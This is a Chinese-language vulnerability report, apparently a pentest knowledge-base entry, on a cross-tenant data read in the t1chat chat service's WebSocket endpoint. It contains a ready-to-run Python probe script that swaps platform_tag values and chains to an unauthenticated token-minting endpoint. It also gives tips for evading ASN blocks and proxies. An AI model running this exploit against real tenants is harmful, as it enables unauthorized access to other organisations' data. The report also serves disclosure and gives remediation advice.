# t1chat 客服中台 /infra/ws：platform_tag 未与 token 租户绑定 → 跨租户读取 FAQ 题库配置

## 结论

```
wss://chat.t1chat.com/infra/ws?token=<TOKEN>&type=0&language=en&platform_tag=<TAG>&connect=1
```

WebSocket 握手只对 `token` 做硬校验；会话建立后加载哪个租户的配置，取决于 **URL query 里客户端可控的 `platform_tag`**，
而不是 token 内声明的租户。于是：

- 任意一枚**合法**聊天 token（本目标可由免鉴权 `generateChatUrl` 为任意 userId 现签，
  见 KB 条目 `t1chat-admin-api-generatechaturl-unauth-any-userid-token-for`）；
- 只要把 `platform_tag` 改成别的租户 tag；
- 服务端即返回**该租户的 FAQ 题库配置**（`mix-tips` 消息里的 `question.data.label` + `id`）。

影响限于租户级公开客服配置/题库（问题标签 + 题目 id），未获得坐席数据或后台管理数据 → low。

## 前置条件

1. 一枚**有效**聊天 token（服务端对 token 是硬校验的，伪造 token 会在 101 之后立刻被 RST）。
2. 能直连 `chat.t1chat.com:443` 的 wss（Cloudflare 前置；本机 DNS 为 fake-IP / 走代理时需解析真实 A 并禁代理）。
3. 能发原始 WebSocket 文本帧的客户端（python `websocket-client` 即可）。
4. 目标租户的 `platform_tag` 值：可从 `generateChatUrl` 返回的 URL / 公开聊天页 URL / 前端 bundle 里枚举。

## 复现

### 1. 取 token（前置链路，一条命令级说明）

`POST https://<租户 admin 域>/admin-api/h5/oauth2/generateChatUrl`（免鉴权，仅 POST）  
body：`{"appId":"<APPID>","language":"en","encryptedBody":"<RSA-PKCS1v15(platform_public_key, {userId,spread,customer})>"}`  
回包 `data` 里的 `?token=<TOKEN>&...&platform_tag=<OWNER_TAG>` 就是本步所需。
（详细构造、padding/紧凑 JSON 等坑见上引 KB 条目。）

### 2. WebSocket 探测脚本

```python
#!/usr/bin/env python3
# platform_tag 跨租户探测：同一 token，只换 query 里的 platform_tag
import json, os, ssl, uuid, sys
os.environ["no_proxy"] = "*"          # websocket-client 会读 HTTP(S)_PROXY，务必绕开
import websocket                       # pip install websocket-client

WS      = "wss://chat.t1chat.com/infra/ws"
TOKEN   = "<TOKEN>"                   # 有效 token，勿落盘原值
PROBE   = "ARTEX-WSPROBE"

def probe(tag, timeout=15):
    url = (f"{WS}?token={TOKEN}&type=0&language=en"
           f"&platform_tag={tag}&connect=1")
    ws = websocket.create_connection(url, timeout=timeout,
                                     sslopt={"cert_reqs": ssl.CERT_NONE})
    frame = {
        "role": "user",
        "content": [{"type": "text", "data": {"text": PROBE}}],
        "timestamp": "2026-11-05T00:00:00.000Z",
        "messageId": str(uuid.uuid4()),
        "sessionId": None,
    }
    ws.send(json.dumps(frame))

    ids, labels = [], []
    try:
        while True:
            raw = ws.recv()
            if not raw:
                print(f"[{tag}] empty frame -> token 无效/被 RST")
                break
            obj = json.loads(raw)
            for c in (obj.get("content") or []):
                if c.get("type") != "mix-tips":
                    continue
                for it in ((c.get("data") or {}).get("list") or []):
                    d = it.get("data") or {}
                    ids.append(d.get("id"))
                    labels.append(d.get("label"))
                ws.close()
                return ids, labels
    except Exception as e:
        print(f"[{tag}] recv error: {e}")
    finally:
        try: ws.close()
        except Exception: pass
    return ids, labels

if __name__ == "__main__":
    for tag in sys.argv[1:]:
        ids, labels = probe(tag)
        pref = sorted({(i or "")[:8] for i in ids})
        print(f"[{tag}] n={len(ids)} id_prefixes={pref}")
        for l, i in list(zip(labels, ids))[:3]:
            print(f"    - {i}  {l}")
```

运行：

```bash
python ws_tenant_probe.py <OWNER_TAG> <TENANT_A_TAG> <TENANT_B_TAG> <TENANT_C_TAG> ZZ_INVALID
```

### 3. 本次实例的观测（用于对照，换实例前缀会变）

| platform_tag | mix-tips question id 前缀 |
|---|---|
| 自有租户 | `93d39a10…` |
| 其它租户 A | `79fd2aae…` / `7fa1ca51…` |
| 其它租户 B | `a48b4df5…` |
| 其它租户 C | `56b338cb…` / `5664a0d7…` / `565f7b0a…` |
| `ZZ_INVALID`（不存在） | 空列表 |

同一 tag 重复两次前缀一致；不同租户前缀互不重叠。

## 判据（四组齐全才算成立）

| # | 请求 | 观测 | 结论 |
|---|---|---|---|
| 1 | 有效 token + **token 所属租户**的 tag | 101 后发 text 帧 → 收到 `mix-tips`，list 非空，id 前缀固定 | 基线 |
| 2 | **同一 token** + 其它租户 tag | 仍收到 `mix-tips`，但 id 前缀与基线完全不同；重放两次一致 | 跨租户读取成立 |
| 3 | 同一 token + 不存在的 tag（`ZZ_INVALID`） | `{"type":"mix-tips","data":{"list":[],"unfinished_orders":[],"latest_failed_orders":[]}}` | 排除随机/前端渲染差异，确证服务端按 tag 查租户配置表 |
| 4 | 无效 token（如 `deadbeef…`）+ 任意 tag | 101 后立即空帧 + `ConnectionAbortedError 10053` | token 是硬校验，缺陷仅在租户选择维度（反证） |

## 失败时的常见原因

1. **握手后立刻空帧/RST**：token 无效或已过期（token 有时效），重新签；也可能是 URL 里 token 被截断
   （`&` 后参数位置错、复制时带了引号）。
2. **`mix-tips` 的 list 为空**：tag 拼写/大小写与租户真实值不符，或该租户确实没配 FAQ。
   必须先跑一个存在的 tag 做阳性对照，否则空列表无法区分"无配置"和"未命中"。
3. **一直收不到 `mix-tips`**：需要**先发一条 `role=user` 的 text 帧**触发；且响应帧类型混杂（greeting 等），
   要按 `content[].type == "mix-tips"` 过滤，不要只看第一帧。
4. **连接超时 / 403 / 526**：本机 DNS 是 fake-IP 或代理劫持。用 DoH 取真实 A，禁代理
   （`no_proxy="*"`，curl 用 `--noproxy "*" --resolve <host>:443:<A>`）。部分出口 ASN 会被目标 ASN 级封禁，换出口再试。
5. **token 能握手但业务报错**：确认 `type=0`、`language` 与 token 一致；本缺陷不依赖 `type` 提权，别把
   `type` 改动带来的异常误判成跨租户失败。

## 影响与边界

- 可读取任意已枚举租户的**客服 FAQ 题库**（问题标签 + 题目 id），以及同帧内的
  `unfinished_orders` / `latest_failed_orders` 空结构（本实例为空）。
- **未**取得坐席会话、工单、订单、后台管理数据；不构成垂直越权。
- 组合前置的免鉴权签票后，无需任何账号即可跨租户读取。

## 修复建议

- 租户上下文必须从 token（服务端签发时写入的 tenant/appId）推导，**忽略或强校验**客户端传入的 `platform_tag`；
- `platform_tag` 与 token 租户不一致时直接拒绝握手（101 之前 403）；
- `generateChatUrl` 增加服务端鉴权，避免 token 本身可被任意伪造（同前置条目）。